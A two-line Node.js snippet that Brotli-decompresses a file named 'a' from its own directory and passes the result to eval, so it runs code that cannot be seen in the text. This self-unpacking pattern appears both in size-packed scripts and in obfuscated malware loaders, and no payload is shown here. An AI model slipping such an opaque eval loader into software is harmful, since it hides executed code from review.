f=require('fs'),z=require('zlib');
eval(String(z.brotliDecompressSync(f.readFileSync(__dirname+'/a'))));
